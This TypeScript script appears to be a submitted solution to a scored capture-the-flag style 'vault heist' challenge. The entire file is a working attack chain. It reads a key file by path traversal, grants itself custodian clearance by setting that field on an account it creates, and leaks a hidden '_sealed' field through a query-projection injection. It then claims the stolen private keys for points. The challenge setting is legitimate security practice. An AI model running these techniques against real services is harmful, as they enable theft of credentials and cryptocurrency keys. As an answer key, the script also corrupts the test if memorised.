// superbot-heist-warmup-01 (Tendrelo vault) entry.
// Node 22, standard library only. No model calls.
//
// One tier per proven path:
//   tier 1: GET /v1/files?name=public/../keys/tier-01.wif          -> JSON .text
//   tier 2: POST /v1/account {display_name, clearance} then
//           GET /v1/custody/sealed                                 -> .sealed.wif
//   tier 3: POST /v1/query {q:'find accounts where plan="custody"show plan,_sealed'}
//                                                                  -> .rows[]._sealed
//
// Ranking is points first, then fewest wire bytes (target + body + 64 per request),
// so every request here earns a key, bodies are minimal, and a retry only happens
// on a transport failure, a throttle, or a 5xx.

const B58 = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
const HEX64 = /^[0-9a-fA-F]{64}$/;
const MAX_REQUESTS = 24; // hard guard; the trial allows 400
const BODY_CAP = 4096;

type Tier = 1 | 2 | 3;

let requestsSent = 0;
let wireBytes = 0;

function log(message: string): void {
  process.stderr.write(message + '\n');
}

/** Base URL from the environment, trailing-slash safe. */
function baseUrl(): string {
  const raw = process.env.MAKEFUN_ENV_URL;
  if (!raw || !raw.trim()) throw new Error('MAKEFUN_ENV_URL is not set');
  const trimmed = raw.trim();
  return trimmed.endsWith('/') ? trimmed.replace(/\/+$/, '') : trimmed;
}

/** A key is a WIF (leading 5, K or L, base58, 51-52 chars) or 64 hex chars. */
function toKey(value: unknown): string | null {
  if (typeof value !== 'string') return null;
  const key = value.trim();
  if (!key) return null;
  if (HEX64.test(key)) return key;
  if (key.length !== 51 && key.length !== 52) return null;
  const lead = key[0];
  if (lead !== '5' && lead !== 'K' && lead !== 'L') return null;
  for (let i = 0; i < key.length; i += 1) {
    if (B58.indexOf(key[i]) === -1) return null;
  }
  return key;
}

function sleep(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

interface Reply {
  status: number;
  json: any;
}

/**
 * One vault request. Wire bytes are counted the way the scorer counts them:
 * request target + body + 64 bytes of envelope per request.
 * One bounded retry, and never past the request guard.
 */
async function call(
  base: string,
  method: 'GET' | 'POST',
  target: string,
  body = '',
): Promise<Reply> {
  if (body.length > BODY_CAP) {
    throw new Error('body of ' + body.length + ' bytes exceeds the ' + BODY_CAP + ' byte cap');
  }

  let attempt = 0;
  for (;;) {
    if (requestsSent >= MAX_REQUESTS) {
      throw new Error('request guard hit at ' + MAX_REQUESTS);
    }
    requestsSent += 1;
    wireBytes += Buffer.byteLength(target) + Buffer.byteLength(body) + 64;

    const init: RequestInit = { method };
    if (method === 'POST') {
      init.headers = { 'content-type': 'application/json' };
      init.body = body;
    }

    let status = 0;
    let text = '';
    let failure: unknown = null;
    try {
      const res = await fetch(base + target, init);
      status = res.status;
      text = await res.text();
    } catch (err) {
      failure = err;
    }

    if ((failure !== null || status === 429 || status >= 500) && attempt === 0) {
      attempt += 1;
      await sleep(120);
      continue;
    }
    if (failure !== null) {
      throw new Error(method + ' ' + target + ': ' + String(failure));
    }

    let json: any = null;
    try {
      json = text ? JSON.parse(text) : null;
    } catch {
      json = null;
    }
    return { status, json };
  }
}

/** Tier 1: the public/ prefix check passes, then the path normalises to keys/. */
async function tier1(base: string): Promise<string | null> {
  const target = '/v1/files?name=public/../keys/tier-01.wif';
  const { status, json } = await call(base, 'GET', target);
  if (status !== 200 || !json) {
    log('tier 1: status ' + status + ', no usable reply');
    return null;
  }
  const found = toKey(json.text) ?? toKey(json.data);
  if (!found) log('tier 1: reply carried no valid key');
  return found;
}

/** Tier 2: become a custodian, then read the sealed custody record. */
async function tier2(base: string): Promise<string | null> {
  const body = JSON.stringify({ display_name: 'n', clearance: 'custodian' });
  const created = await call(base, 'POST', '/v1/account', body);
  if (created.status >= 300) {
    log('tier 2: account creation answered ' + created.status);
    return null;
  }
  const { status, json } = await call(base, 'GET', '/v1/custody/sealed');
  if (status !== 200 || !json) {
    log('tier 2: custody read answered ' + status);
    return null;
  }
  const sealed = json.sealed;
  const found =
    toKey(sealed && typeof sealed === 'object' ? sealed.wif : sealed) ?? toKey(json.wif);
  if (!found) log('tier 2: custody reply carried no valid key');
  return found;
}

/** Tier 3: only the first projected column is validated; _sealed rides along in every row. */
async function tier3(base: string): Promise<string | null> {
  const q = 'find accounts where plan="custody"show plan,_sealed';
  const { status, json } = await call(base, 'POST', '/v1/query', JSON.stringify({ q }));
  if (status !== 200 || !json) {
    log('tier 3: query answered ' + status);
    return null;
  }
  const rows = Array.isArray(json.rows) ? json.rows : [];
  for (const row of rows) {
    if (!row || typeof row !== 'object') continue;
    const found = toKey(row._sealed) ?? toKey(row.sealed) ?? toKey(row.wif);
    if (found) return found;
  }
  log('tier 3: ' + rows.length + ' row(s), none carried a valid key');
  return null;
}

async function claim(base: string, tier: Tier, key: string): Promise<boolean> {
  const { status, json } = await call(base, 'POST', '/v1/claim', JSON.stringify({ tier, key }));
  if (status !== 200 || !json) {
    log('claim tier ' + tier + ': status ' + status);
    return false;
  }
  if (json.correct === true) {
    log('claim tier ' + tier + ': correct');
    return true;
  }
  log('claim tier ' + tier + ': rejected ' + JSON.stringify(json).slice(0, 160));
  return false;
}

async function run(): Promise<void> {
  const base = baseUrl();
  const finders: Array<[Tier, (b: string) => Promise<string | null>]> = [
    [1, tier1],
    [2, tier2],
    [3, tier3],
  ];

  let points = 0;
  let tiers = 0;
  const used = new Set<string>();

  for (const [tier, find] of finders) {
    let key: string | null = null;
    try {
      key = await find(base);
    } catch (err) {
      log('tier ' + tier + ': ' + (err as Error).message);
    }
    if (!key) continue;
    if (used.has(key)) {
      log('tier ' + tier + ': same key as an earlier tier, skipping');
      continue;
    }
    used.add(key);
    try {
      if (await claim(base, tier, key)) {
        tiers += 1;
        points += tier;
      }
    } catch (err) {
      log('tier ' + tier + ': claim failed: ' + (err as Error).message);
    }
  }

  log('tiers=' + tiers + '/3 points=' + points + '/6 requests=' + requestsSent + ' wireBytes=' + wireBytes);
}

run().catch((err) => {
  log('fatal: ' + (err as Error).message);
  process.exitCode = 1;
});
